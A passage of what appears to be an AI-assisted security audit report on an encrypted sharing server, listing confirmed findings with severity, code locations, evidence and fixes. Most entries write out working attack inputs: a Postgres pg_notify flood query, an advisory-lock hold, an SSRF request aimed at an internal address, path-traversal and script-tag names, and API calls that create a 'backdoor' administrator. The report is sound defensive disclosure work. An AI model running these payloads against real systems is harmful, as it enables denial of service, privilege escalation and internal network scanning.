- Attack: With `eds.auth.max.failed.attempts=3`, send 3 (BLACKBOX-3: 4) wrong logins for the administrator's name; the correct passphrase is then answered `401 Cannot authenticate...` for the lock time (15 minutes, up to a day by setting). Case variants (`BOB`, ` bob`, `bOb`) and 30 parallel requests hit the same counter; no per-address component, so three requests per lock period keep an account out.
- Evidence: `post("/members/login", auth("sysadmin", <right passphrase>))` after 3 wrong attempts: `Cannot authenticate the Account from the given Credentials.` (it happened by accident to the admin during the large-credential test, AVAIL-5). BLACKBOX-3 `t`-runs: `alice` and `admin1` both 401 after the wrong attempts; only a second administrator (`adm2`, not locked) could set the setting back to 0, after which both logged in at once. PoCs: `crypto/lib.py`, `blackbox/t5.py`.
- Impact: Targeted denial of service of a chosen account for as long as the attacker repeats; if the System Administrator is the only administrator, passphrase use (settings, MasterKey request, createMember) is blocked for `eds.auth.lockout.minutes`. Existing sessions keep working.
- Suggested fix: Lock per (account, source address) or use progressive delay instead of a hard lock; never hard-lock the System Administrator out of settings and the MasterKey request (let it unlock from the local management port or by a second administrator); let an administrator end a lock; do not show `firstAdministrator`/`mustChangePassphrase` to non-administrators (ACCESS-3).

### AUTH-3: Unauthenticated oracle for account names, pending invitations and Circle membership (a request with a circleId answers before the passphrase is checked)

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-1; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: eds-core/.../managers/AuthAttempts.java:100-108 (findAccount), model/CommonDao.java:675-688 (findMemberByNameAndCircleId throws IDENTIFICATION_WARNING), AbstractManager.java:379-391 (verifyAccount); reachable through every CircleIdRequest (fetchTrustees, data, circles, trustees ...)
- Attacker position: Anonymous network client.
- Attack: `POST /trustees/fetchTrustees {"accountName":<guess>,"credential":"<anything>","circleId":"00000000-0000-0000-0000-000000000000"}` (the Circle need not exist). An existing non-ADMIN account (also one with a pending invitation) is answered `404 No Trustee information found for member '<name>' ...` in about 5 ms, without PBKDF2 and without counting an attempt. An unknown name and every ADMIN account get `401 Cannot authenticate...` after about 200 ms of PBKDF2. With a real Circle id the same request tells whether a name is a Trustee of that Circle (401 for a Trustee, 404 for a non-member).
- Evidence: `bob 00000000 404 No Trustee information found ... 0.007`; `nosuchuser 00000000 401 Cannot authenticate ... 0.206`; `carol (pending invitation) ... 404 ... 0.005`; `sysadmin ... 401 ... 0.210`; with the real Circle id `bob 5e073930 401` (member) against `carol 5e073930 404` (not a member). PoC: `crypto/lib.py`.
- Impact: Undoes the design that an unknown name is answered as a wrong passphrase after the same work: anonymous, fast, uncounted enumeration of all standard user names, of names with a pending invitation, and of the Circle membership of a name for a known Circle id. The 404/401 split also shows which names are NOT standard users (ADMIN accounts look like unknown names).
- Suggested fix: With a circleId in the request run the same path as without it: check the passphrase of the named account first and answer a non-member with the same 401 after the same work; only an authenticated member may get IDENTIFICATION_WARNING.

### AUTH-4: A Session alone suffices for operations which create durable access or destroy data (createMember with ADMIN role, inviteMember, alterMember, settings, Circle delete, rotation)

- Severity: Medium (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC) for createMember; the Circle delete/rotation part of AUTHZ-6 is the 403/200 matrix plus reading
- Found by: CRYPTO-8, AUTHZ-6; PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/authz/`
- Severity note: CRYPTO-8 Medium, AUTHZ-6 Low. Kept Medium: the stolen-Session attack of CRYPTO-8 is reproduced and turns a Session theft into a durable administrator. The rule for who may delete a Circle is ACCESS-1.
- Where: ProcessMemberManager.java:requirePassphraseFor (~395-420; CREATE is not in the list that needs the passphrase), createMember (~160-190), inviteMember, alterMember; ProcessCircleManager.deleteCircle / hasAdminRights (~70-80, 270-310); `PUT /circles/{id}/rotation`; removal of Trustees; compare the principle stated in the comment of ProcessMemberManager ("what would keep the account from its owner, or outlast the Session, needs the passphrase")
- Attacker position: Holder of a stolen or leaked Session (browser storage, a log, XSS, a `?token`-style URL of a client).
- Attack: (a) `POST /members/createMember {credentialType:SESSION, credential:<token>, newAccountName:"backdoor", newCredential:<known>, memberRole:"ADMIN"}`, then log in as `backdoor`, change the passphrase and keep a full (non-first) administrator account after the stolen Session has expired or the administrator logged out. (b) With a Circle administrator's Session: `DELETE /circles/{circleId}`; `PUT /circles/{id}/rotation` repeatedly (each starts a re-encryption of the whole Circle).
- Evidence: Created `backdoor` as ADMIN with a session only (`200 ... successfully added`), logged in, `updateMember` with a new passphrase 200, `POST /settings` as backdoor 200 (it can lower iterations, disable the lock, change session settings: INPUT-2). AUTHZ `t2.py`: A and S may delete a Circle, B, C, D, E refused (the delete itself was not run on the shared Circles). Own account delete/invalidate already need the passphrase (`requirePassphraseFor`). PoCs: `crypto/lib.py`, `authz/t2.py`.
- Impact: Session theft becomes durable administrator access, which the design says a Session must not give; a non-first administrator controls the security settings. One stolen Circle-administrator Session destroys a Circle irreversibly; repeated rotation is a cheap load amplifier.
- Suggested fix: Require the passphrase (credentialType PASSPHRASE) or a fresh re-authentication timestamp on the Session for createMember, inviteMember, alterMember, deleteMember of others, settings, MasterKey requests, deleting a Circle and removing the last administrators; rate-limit rotations per Circle.

### AUTH-5: An invitation can be accepted by many parallel requests; the last writer wins the account

- Severity: Medium (see note)
- Status: Fixed (b4007a18): accepting an invitation locks and re-reads the account; one winner.
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-9, BLACKBOX-1; PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/blackbox/`
- Severity note: CRYPTO-9 Low, BLACKBOX-1 Medium. Kept Medium: the window is the whole transaction (about 200 ms PBKDF2 plus writes), not a few instructions, and the loser is told success.
- Where: ProcessMemberManager.java:processInvitation (~790-880): `findMemberByName`, `invitationMatches`, then `setInvitationExpire(null)` and `updateMemberPassword` without row lock or compare-and-set
- Attacker position: Holder or interceptor of an invitation token, unauthenticated (also the inviter, who is given the token: AUTH-7).
- Attack: N parallel `POST /members/updateMember` with `credentialType: INVITATION`, the same token and a different `newCredential` each.
- Evidence: 12 parallel accepts returned `[200 x 12]`; afterwards only passphrase no. 11 logged in, the other 11 accepters got a 200 but a dead passphrase (`blackbox/t4.py`). Two parallel accepts for `dave`: both `The invitation was successfully processed`, only the second passphrase logged in (`Aa1!.. 401`, `Zz9!.. 200`; `crypto/`). A sequential replay gives 401 "The given invitation is invalid".
- Impact: Someone who sees the token (mail, chat, the inviter) can race the invited person and take the account even if the invited person accepts first and is told success; the Circle grant and vault of the loser are overwritten. The one-time claim is not atomic.
- Suggested fix: Consume the invitation atomically: lock the member row (`lockMemberIfThere`) and re-read `invitationExpire`/marker inside the transaction, or `UPDATE ... SET invitation_expire = NULL WHERE id=? AND invitation_expire IS NOT NULL` (or `private_key = 'INVITATION'`) and continue only when one row changed.

### AUTH-6: A pending invitation outlives the rights of the one who issued it

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-1; PoC folders: `.claude/scratch/review/authz/`
- Severity note: Single report.
- Where: ProcessMemberManager.java `inviteMember` (grant stored ~232-245 with `trustLevel` and the inviter's sealed Circle Secret) and `processInvitation` (~700-770): at acceptance the grant becomes a Trustee row without looking at the inviter again; `InvitationEntity` has no reference to the inviter; no endpoint lists or revokes a pending invitation (`deleteMember` is System Administrator only)
- Attacker position: A Circle administrator who is about to be demoted or removed (rogue or compromised), or the holder of a leaked token.
- Attack: A is admin of c3 and makes B admin. B invites `newbie` into c3 with `trustLevel` ADMIN and keeps the token. A demotes B to READ. B (or anyone with the token) accepts: `newbie` becomes ADMIN of c3 with the Circle Secret. Same when the inviter is removed from the Circle and the account deleted (removal ends the grant only once the asynchronous rotation of the Circle Secret has started; demotion never ends it).
- Evidence: `python3 authz/poc_invite_after_demotion.py` prints `inviter demoted to READ`, `accept {'returnCode': 200 ...}` and trustees `[('alice','ADMIN'),('bobby','READ'),('pocnew...','ADMIN')]`. By hand: inviter2 invited, removed from the Circle and deleted, invitation still accepted (`newbie2` ADMIN in c3). After the rotation completed (`rotation: None`) the same acceptance gave no access (`newbie3`: 404 no trustee).
- Impact: A removed or demoted Circle administrator keeps a way back in for the life of the invitation (`eds.invitation.timeout.hours`, default 168 h) and the Circle administrators cannot see or cancel it.
- Suggested fix: Store the inviter on the grant; at acceptance require the inviter to still be a Trustee of the Circle with ADMIN (else drop the grant) and cap the granted level at the inviter's current level; delete the grants of a Member when it is demoted below ADMIN, removed from the Circle or deleted; add list and revoke of pending invitations for Circle administrators (see also AUTH-9).

### AUTH-7: Any Member can mint accounts without the System Administrator (open registration), including accepting their own invitation

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-2; PoC folders: `.claude/scratch/review/authz/`
- Severity note: Single report.
- Where: ProcessMemberManager.inviteMember (~205-250), ProcessCircleManager.perform (anyone may create a Circle and becomes its ADMIN), processInvitation; contradicts `createMember` ("Members are not permitted to create new Accounts") and the `PROCESS_MEMBER` doc in Permission.java
- Attacker position: Authenticated low-privilege Member.
- Attack: E (member of no Circle) creates a Circle (`POST /circles`), is its ADMIN, invites `sybilN` (`POST /members/inviteMember`, the token is returned to the inviter) and accepts it himself with `updateMember` `credentialType: INVITATION`. Repeat without limit: no quota on Circles, pending invitations or accounts.
- Evidence: `python3 authz/poc_sybil_accounts.py`: 5 accounts made and logged in by E, the account list grew from 16 to 21; the accounts appear in every Member's `GET /members`.
- Impact: The System Administrator cannot control who has an account; unlimited sybil identities (display-name spoofing INPUT-8, name squatting AUTH-9, member list and database growth, more Circles). If open registration is intended nothing says so and nothing limits it.
- Suggested fix: Decide the rule and enforce it: a setting for who may invite (System Administrator only, or Circle administrators), a quota for pending invitations per Member and per stone, and do not return the token to an inviter when the System Administrator wants to control it.

### AUTH-8: Dummy PBKDF2 for an unknown name uses the current iteration setting, not the account's: timing oracle for names after a change of eds.crypto.pbe.iterations

- Severity: Medium
- Status: Open (partly fixed in b4007a18): the dummy work equals the costliest account; older cheaper accounts stay cheaper than an unknown name until their keys are re-derived at login.
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-2; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: AbstractManager.java:523-525 (spendThePassphraseCost: `settings.getPasswordIterations()`), :511-514 (unknownAccount); an existing account derives with its own stored `pbe_iterations` (generateMemberKey ~830); no rehash at login
- Attacker position: Anonymous network client, after the administrator has changed the iteration setting (as OWASP advice expects over time).
- Attack: Send wrong-passphrase logins for guessed names and compare the time: accounts made before the change take their old cost, unknown names the new cost.
- Evidence: With `eds.crypto.pbe.iterations=5000000`: unknown name login 4.53 s, existing account `bob` 0.19 s. With default settings everywhere 40 interleaved samples each of existing, unknown, pending-invitation and admin names were all about 0.21 s median (no oracle before the change). PoC: `crypto/lib.py`.
- Impact: Names of accounts older than the last iteration change can be enumerated by timing; iterations are never raised for an existing account at login, so such an account keeps its old cost until the passphrase changes.
- Suggested fix: Derive the dummy with the iteration count of a real account (median or lowest stored value) and re-derive with the current count on a successful login to upgrade accounts.

### ACCESS-1: Any ADMIN-role account (not only the first) can delete any Circle and any Member and change all settings; the rule for deleting a Circle contradicts its Javadoc

- Severity: Medium (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-7, AUTHZ-6 (partly); PoC folders: `.claude/scratch/review/blackbox/`, `.claude/scratch/review/authz/`
- Severity note: BLACKBOX-7 Medium, AUTHZ-6 (rule part) Low. Kept Medium. The Session-only part of AUTHZ-6 is AUTH-4.
- Where: ProcessCircleManager.java:76, 93-95 (`hasAdminRights()` true for every `MemberRole.ADMIN`), `deleteCircle` :325-349 (deletes trustees, content and Circle); its Javadoc says "can only be performed by the System Administrator" while the code also allows any Circle administrator (trust level ADMIN); SettingManager (the check is the ADMIN role, not "first administrator"); deleteMember
- Attacker position: Second (or later) Administrator account, or a compromised one; also a Circle administrator relying on the Javadoc.
- Attack: `adm2` (made ADMIN by the first administrator, who alone may make administrators) calls `DELETE /circles/<CircB id>` without being a Trustee, `DELETE /members/<carol>`, `POST /settings`.
- Evidence: `blackbox/t17.py`: `delete circle CircB 200 ... has successfully been removed from EDS`; `delete carol 200`; settings read and write 200; status and status/keys 200; Trustee lists and Circle metadata of every Circle readable. AUTHZ-6 matrix (`authz/t2.py`): A and S may delete, B, C, D, E refused. AUTHZ also confirms a second administrator can rename Circles and set settings, but cannot create, alter or delete administrators, delete the first administrator, call the MasterKey operation or read data of a Circle he is not a Trustee of.
- Impact: One extra administrator can destroy the encrypted data of every Circle in one call although it cannot read it. SECURITY.md's Operator row lists "delete the victim to orphan the Circle" as refused, but not this direct deletion; the separation Circle administrator versus System Administrator is thin.
- Suggested fix: Decide and document who may delete a Circle; limit Circle update/delete/rotate to Circle administrators (Trustee ADMIN), give the System Administrator metadata and a recoverable "disable Circle" path; restrict settings and member deletion to the first administrator or require a second approval for Circle deletion; align the Javadoc.

### ACCESS-2: A Circle administrator can force any existing Member into a Circle without consent and chooses that Member's Circle secret

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-4; PoC folders: `.claude/scratch/review/blackbox/`
- Severity note: Single report.
- Where: ProcessMemberManager.java:239-241 (`inviteMember` for a name with an account calls `addToCircle` at once), :339-357 (`addToCircle`, `sealTrusteeSecret(... secret)`)
- Attacker position: Any authenticated Member (anyone can create a Circle and be its administrator).
- Attack: `POST /members/inviteMember {newAccountName:"bob", circleId:<own Circle>, secret:"<attacker value>"}` with the session of any Circle administrator; names are case-insensitive and the account list is visible to every Member.
- Evidence: `blackbox/t4.py`: alice added bob to her Circle ("The Member 'bob' was added to the Circle 'CircA'") with no step on bob's side; in the Rune run a standard user added the System Administrator `racer2` with `newAccountName:"Racer2"`.
- Impact: Unsolicited membership (spam, harassment, Circle name and content shown to the target); with an attacker-chosen `secret` an E2E client that treats the secret as the wrapped Circle key may use an attacker-known key. The target can only leave afterwards, if the last-member rule allows it.
- Suggested fix: For an existing account create a pending join the Member must accept (as for new accounts), or refuse unless a Circle is already shared; do not accept `secret` for existing accounts until accepted.

### CRYPTO-1: The "128 bit" entropy estimator accepts natural-language and keyboard-pattern passphrases (and MasterKey secrets) of 20-45 bits

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-3; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: eds-core/.../jce/EntropyVerifier.java (class comment admits it: "A passphrase of common words not on the blocklist is rated by its characters"); used by AbstractManager.verifyEntropy (createNewAccount, updateMember, processInvitation) and MasterKeyManager.setupMasterKey
- Attacker position: Anyone who guesses passphrases (online, or offline after a copy of the database plus MasterKey); a Member who chooses the passphrase.
- Attack: The verifier is satisfied by character count and pool, not by how the secret was made. Accepted by createMember: `my dog barks at the mailman every morning`, `i love my wife and my two kids so much`, `the quick brown fox jumps over the lazy dog`, `london paris berlin madrid rome`, `horse battery staple correct`, `1q2w3e4r5t6y7u8i9o0p-=[];`. Rejected: repeats, leet variants of "password", name-based ones. The error text itself recommends several random words.
- Evidence: `POST /members/createMember` (admin session) with each value as newCredential: ACCEPTED for the six. A MasterKey file containing `london paris berlin madrid rome` was accepted at first setup (`stone2.log`: `The MasterKey was set up, version 1.`). PoC: `crypto/lib.py`, `crypto/stone2.log`.
- Impact: The stated floor (128 bits) does not hold; a pangram, a short word list or a keyboard walk is about 20-45 bits. With the lock off by default (AUTH-1) such passphrases fall to an online dictionary attack at about 40 guesses/s, and offline to anyone with the database and the MasterKey (CRYPTO-3).
- Suggested fix: Bundle a real word list (zxcvbn-style tables) and charge per word, or generate the passphrase server-side/offer a generator; for the MasterKey require a binary/random source of at least 256 bits (reject text) instead of an estimate.

### CRYPTO-2: POST /masterKey reads its source URL before any passphrase check while the stone is locked or unclaimed: blind SSRF, timing oracle, and a block of the unlock path

- Severity: Medium (see note)
- Status: Open (the fresh, unclaimed stone is closed by the claim code of ACCESS-4 (04298471): `checkPermitted` asks for it before anything is read from the source; the locked stone which has accounts stays as described)
- Confirmation: CONFIRMED (PoC) on a fresh locked stone; SUSPECTED for a locked stone which already has accounts (the attacker must then name the System Administrator, e.g. "admin"; cannot be reproduced on in-memory H2 because it loses the MasterKey row on restart; confirm on PostgreSQL by starting without EDS_MASTERKEY_URL)
- Found by: HTTP-3, CRYPTO-14, CRYPTO-21 (partly); PoC folders: `.claude/scratch/review/http/`, `.claude/scratch/review/crypto/`
- Severity note: HTTP-3 Medium, CRYPTO-14 Low (suspected). Kept Medium (the confirmed case).
- Where: eds-core/.../managers/MasterKeyManager.java:perform (~145-165, locked branch `readSecretWhileLocked`), `readRawSecret` (~164-200, 345-360), `checkPermitted` (~329-340: only `admin.getName().equalsIgnoreCase(name)`, a different folding than CaseFolding); jce/MasterKey.java:readHttps (403-420), readMasterKeySecretFromUrl (https and file sources)
- Attacker position: Anonymous network client; stone started without EDS_MASTERKEY_URL (STONE_MASTERKEY=none, a documented mode) or a fresh stone with zero accounts; for a locked stone with accounts, someone who knows the administrator's name.
- Attack: `POST /api/v1/masterKey {"accountName":"attacker","credential":"<b64>","url":"https://10.0.0.5:8443/"}` (or a `file:` path). While locked the passphrase cannot be checked first, so the URL is fetched (https only, no redirects, 5 s deadline, 16 KiB size limit). The answer is always `401 Invalid credentials.` but the duration differs; two such requests hold both fetch slots and block the real administrator's unlock (`SOURCES_BUSY`).
- Evidence: A local listener on 127.0.0.1:18113 received the TLS ClientHello (`LISTENER GOT CONNECTION ... b'\x16\x03\x03...'`); timings: open port with failing TLS 0.37 s, closed port 0.01 s (ConnectException), blackholed address 5.01 s (SocketTimeoutException); the server log records the failure kind, not the URL. PoC: `http/lis.py` plus the loop in `http/stone3.log`. The `file:` size/existence timing of CRYPTO-14 was read, not reproduced.
- Impact: Port/host scan of the internal network from the stone (HTTPS), outbound TLS handshakes to chosen hosts, file-existence timing, bounded to a few concurrent fetches; the unlock path of a locked stone can be blocked. No data is returned. On a fresh locked stone the claimer also chooses the MasterKey source (see ACCESS-4).
- Suggested fix: When locked and an administrator exists, fetch only for the exact administrator name and make the fetch constant-time (always the full deadline, same answer); refuse private/loopback/link-local targets unless the URL comes from the environment; or while locked accept only `secret`, not `url`, from the network, or read only the URL stored or configured at start; rate limit by source.

### CRYPTO-3: The MasterKey is not stretched and its key check value sits in the database: offline guess oracle for a weak MasterKey source

- Severity: Medium
- Status: Open
- Confirmation: SUSPECTED (the acceptance of a phrase secret is confirmed in CRYPTO-1; the offline step needs a database copy; confirm by setting up a stone with a phrase MasterKey, dumping `eds_masterkey.kcv` and recomputing the HKDF in a script)
- Found by: CRYPTO-4; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: eds-core/.../jce/MasterKey.java:176-195 (derive: HKDF-SHA512, fixed salt "eds/masterkey", KCV = expand label "eds/mk/kcv"), column `eds_masterkey.kcv`, MasterKeyManager.java:197-205 (setupMasterKey only runs EntropyVerifier)
- Attacker position: Someone with read access to the database (backup, replica, SQL injection).
- Attack: Read `eds_masterkey.kcv`; for each candidate secret compute HKDF-Extract/Expand (microseconds) and compare. A passphrase-like MasterKey (accepted today) falls in seconds to hours; the MasterKey then removes the outer layer of every wrapped value (private keys, Circle key wraps, salts), leaving only PBKDF2 (210000 iterations) between the attacker and the member passphrases.
- Evidence: Code reading only.
- Impact: The documented kill-switch property ("without the MasterKey a copy of the database gives nothing to test password guesses against") depends on the source being random; the code accepts weak ones and stores a verifier.
- Suggested fix: Refuse non-random sources (min 32 random bytes, no UTF-8 text), or store the KCV as an HMAC under a value not derivable from the secret alone; document that the source must come from a CSPRNG.

### AVAIL-2: Anonymous flood of wrong-passphrase logins exhausts the PBKDF2 places: legitimate logins fail with 503 (SERVICE_BUSY)

- Severity: Medium (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-7, HTTP-2, BLACKBOX-2; PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/http/`, `.claude/scratch/review/blackbox/`
- Severity note: All three Medium. The limit is deliberate (CPU protection); the cost is that the attacker decides who gets a place.
- Where: jce/PassphraseLimit.java (places = half the processors, waiters wake with signalAll, 2000 ms wait then SERVICE_BUSY; :90-105, 186), jce/Crypto.java:generatePasswordKey, AbstractManager.java:verifyRequest/unknownAccount; POST /members/login and every endpoint taking a passphrase (createMember, updateMember, masterKey); Settings.java:259
- Attacker position: Anonymous network client; no valid account name needed.
- Attack: 40-150 threads loop `POST /members/login` with an unknown name and a wrong passphrase (each costs the stone one PBKDF2 because an unknown name runs the dummy derivation); real logins must win a place against them.
- Evidence: CRYPTO-7 (60 threads, 16-core host, 8 places): legit admin logins `[(200, 2.11), (200, 1.96), (503, 2.0), (200, 2.21), (503, 2.0), (503, 2.0), (503, 2.0), (200, 1.17)]` against 0.2 s normally; 646 attacker requests in about 6 s; log `answered as busy ... 8 passphrase(s) are checked at once`. HTTP-2 (150 threads, 3 s): legit `[(2.0, 503), (2.29, 200), (2.01, 503), ...]`, flood codes `{401: 358, 503: 837}`. BLACKBOX-2 (40 threads, 4 s): legit `{200: 1, 503: 1}`; 60 parallel wrong logins `{401: 40, 503: 20}`. PoCs: `crypto/flood.py`, `http/`, `blackbox/t5.py`.
- Impact: Login (and createMember/updateMember/masterKey) denial for all users while the flood lasts, with a few dozen connections and no credentials; session-token requests are unaffected; no lasting damage. A reverse-proxy rate limit by IP is the only defence and the docs do not require one.
- Suggested fix: Fair queueing per source address (forwarded address) and per account name, a smaller budget for unknown/failing names, reserved places for accounts with recent success, a cheap pre-check (token bucket or proof of work) before taking a place; document the proxy rate limit as a requirement.

### AVAIL-3: Pre-authentication WebSocket slots (256 global) can be held by anonymous clients, refusing real users

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-5; PoC folders: `.claude/scratch/review/http/`
- Severity note: Single report.
- Where: eds-core/.../socket/SocketHub.java:279-292 (MAX_WAITING_FOR_AUTH=256, AUTH_TIMEOUT_SECONDS=10); SocketEndpoint.java:49-53
- Attacker position: Anonymous network client.
- Attack: Open 300 WebSocket connections to /api/v1/socket and send nothing (re-open every 10 s when dropped).
- Evidence: `node http/ws3.js <session>`: `opened 300 refused 1013: 44 | legit client: no answer closed 1013 Too many connections wait for AUTH` (the legitimate AUTH client was refused).
- Impact: Chat, calendar and presence live features unavailable to everyone while the attacker keeps about 256 idle sockets; no data impact. The limit is global, not per source.
- Suggested fix: Per-IP (forwarded address) limit of waiting connections, shorter AUTH deadline (3-5 s), and authenticate during the upgrade (a short-lived ticket in the URL or subprotocol header) so unauthenticated sockets never occupy the pool.

### INPUT-1: Names are not validated or normalised: account names accept look-alikes, zero-width, bidi, NBSP, NUL, lone surrogates, NFC/NFD variants and even an empty name; Circle, object and entry names accept control and bidi characters

- Severity: Medium (see note)
- Status: Fixed (b4007a18): one name rule: trim, NFC, no empty, control, format, unassigned, private-use or surrogate characters; look-alikes of other scripts are documented, not solved.
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-12, BLACKBOX-5, HTTP-8, BLACKBOX-13 (partly); PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/blackbox/`, `.claude/scratch/review/http/`
- Severity note: CRYPTO-12 Low, HTTP-8 Low, BLACKBOX-5 Medium. Kept Medium: BLACKBOX-5 shows an empty-name account and look-alikes of the System Administrator, and one central validator fixes all of it. The unvalidated public key of BLACKBOX-13 is INPUT-6; its stored-markup half is covered here (Rune renders it as text: see Checked and found sound).
- Where: eds-api/.../requests/AbstractRequest.java:109-111, 311-318 (non-empty check uses `Character.isWhitespace`; name validation is length only); ProcessMemberManager.java:180, 231 (`newAccountName.trim()` after validation; `trim()` strips every char <= U+0020), :536 (`updateOwnAccountName`), createMember/inviteMember; entities/CaseFolding.java (lower-casing per code point, no NFKC or confusable check); data/Circle/entry name validation; stream/ContentPolicy.java:67-95 (asciiName/percentEncode). The display name has a rule (no Cc/Cf), the other names do not
- Attacker position: System Administrator (createMember), any Circle administrator through inviteMember (can invite arbitrary new names), any Member (rename, Circle/object names).
- Attack: Create or invite `bоb` (Cyrillic o), `аlice`, `bob`+U+200B, `bo`+U+202E+`b`, `admin1`+NBSP, `ＡＬＩＣＥ`, `bob` with a NUL, `a`+lone surrogate, `é` as U+00E9 and as `e`+U+0301, `K` (Kelvin sign), and `inviteMember` with `"\u0000"` (control characters only): all 200 next to the real names. `createMember` with `newAccountName: "x\nFORGED-CREATE"` is stored with the newline. A Data Object named with U+202E, `../../etc/passwd` or quotes/CR LF is accepted; Circle names such as `‮Circ<script>` and data names with markup are accepted. Consistent case folding itself held (`İx` collides with `ix`, `kK` with `KK`).
- Evidence: `blackbox/t10.py`: all created (200) next to `alice`/`admin1`; member list shows `'admin1\xa0'`, `'аlice'`, `'‮zz'`; the `\u0000` invite created an account whose name is the empty string (it can never log in or be referenced). CRYPTO-12 stone.log and fetchMembers listings. HTTP-8: download shows `Content-Disposition: inline; filename="../../etc/passwd"; filename*=UTF-8''..%2F..%2Fetc%2Fpasswd` and `filename="___ _"; filename*=UTF-8''%C3%A5%C3%A6%C3%B8%20%E2%80%AE` (RLO preserved); CR/LF/quote are NOT injected into headers (replaced by `_` / percent-encoded) and nothing user-supplied forged the server log. PoCs: `crypto/names*`, `http/fuzz*.py`, `blackbox/t10.py`.
- Impact: Impersonation of Members and of the System Administrator wherever the account name is shown (the "(username)" in the room member view), name squatting that blocks the real person, an empty-name junk account visible to all, filename spoofing in the save dialog (`evil\u202egnp.exe`), control characters that reach Tolk (CLI-1, CLI-3); a NUL may be rejected by PostgreSQL with an error path that returns the persistence message (untested). Lock bypass by look-alike is not possible (each variant is its own account).
- Suggested fix: One server-side validator for every name: normalise to NFC/NFKC before the case fold and the uniqueness check; reject Cc, Cf, bidi (U+202A-202E, U+2066-2069), unassigned and unpaired surrogate code points, NBSP-like spaces and path separators; require a non-empty visible name; optionally refuse mixed-script account names; apply on create, invite and rename; in ContentPolicy.contentDisposition strip them and drop slashes from the fallback filename.

### PEER-1: Sealed-message assembly on the peers channel is O(n) per piece and unbounded across senders: any database user can stall the channel of all stones for minutes and fill memory

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: DATA-2; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report.
- Where: eds-core/.../peers/Peers.java:392-420 (`assemble`: `partials.values().removeIf(...)` on every multi-piece notification; `hasTooManyIncomplete` is a scan too; MAX_INCOMPLETE=64 is per sender and the sender is an attacker-chosen 32-character string), :381 `received`; PostgresPeers.java:233 `hear` (one thread processes everything in order)
- Attacker position: Anyone who can connect to the database with any role, including a read-only role (NOTIFY needs no privilege); or a stone's own channel.
- Attack: `select count(pg_notify('eds_stones','1.'||md5(i::text||clock_timestamp()::text)||'.1.299.0.'||repeat('A',7000))) from generate_series(1,30000) i` (one statement, about a second). Each row is a different "sender" with a 299-piece message, so each creates a Partial (299-slot list + 7 KB piece) dropped only after 30 s, and each next piece costs a scan of all of them (quadratic).
- Evidence: `python3 data/flood.py 30000`: propagation of a settings change from stone 1 to stone 2 0.9 s baseline, 45.1 s with the flood; about 50 CPU-seconds spent (one core pegged), RSS 340 MB -> 1.2 GB, heap used 74 MB -> 536 MB; the cost grows with the square (100000 about 8 minutes) and the JDBC driver buffers meanwhile.
- Impact: Everything the channel carries (settings reload, key withdrawal, access changes for sockets, rotation waits, presence) is delayed for minutes on every stone and memory is loaded, with no credential of the stone. SECURITY.md says what isn't sealed "is dropped at once, before anything is read of it"; partial pieces are kept before any seal check. Security-relevant messages (KEY_WITHDRAWN) arrive late.
- Suggested fix: A global cap on partials (count and bytes, oldest dropped), O(1) expiry (queue ordered by creation), accept a multi-piece message only when `count` is plausible for the type, rate-limit pieces per second, cheap checks first on the listener thread; consider an authenticated first piece (a short MAC-ed header with the sender's number).

### PEER-2: A database user can hold the advisory locks of the claims and so stop all rotations (and the sanity check) on all stones

- Severity: Medium
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: DATA-4; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report.
- Where: eds-core/.../peers/PostgresClaims.java:90-118 (`pg_try_advisory_lock(kind, id)`, kind = 0x45445352 ROTATION / 0x45445353 SANITY, id = the Circle's internal id, or 0), rotation/CircleRotations.java:155-171 (a refused claim is treated as "another stone has it", ELSEWHERE for a while), eds-quarkus SanitizerSchedule.java:70
- Attacker position: Any role which can connect to the database.
- Attack: `select pg_advisory_lock(1162105682, <circle internal id>); select pg_sleep(...)` in a session; then `rotateCircle` on that Circle (or a removal of a Member).
- Evidence: `python3 data/claimdos.py hold`: with the lock held the key of the Circle stays `191:ACTIVE` after rotateCircle plus further requests and 10 s; after the lock is released the same call gives `193:ACTIVE` (a rotation ran). Same for SANITY with id 0.
- Impact: The rotation which removal of a Member triggers (the control which locks a removed Member out of the secret) is silently held back for as long as the lock is held, on every stone (only a debug log); the sanity check can be switched off the same way. Needs only a connection, no write rights.
- Suggested fix: Log a warning (visible in status) when a claim is refused longer than a stone's own interval and the holder is not a known stone (`pg_locks` pid vs `pg_stat_activity` application_name); use a lock key space derived from the MasterKey; fall back to a lease row in the database with the stone id; expose "rotation overdue" in the status sample.

### WEB-1: Decrypted staged files and paused downloads are not removed when the session ends by itself (expiry, 401, closed tab), only at an explicit logout

- Severity: Medium
- Status: Open
- Confirmation: SUSPECTED (confirm: start a download in a chamber, let the session expire or answer 401, then read the OPFS directory `rune-downloads` and the IndexedDB `rune`/`downloads` of the origin)
- Found by: RUNE-2; PoC folders: `.claude/scratch/review/rune/`
- Severity note: Single report.
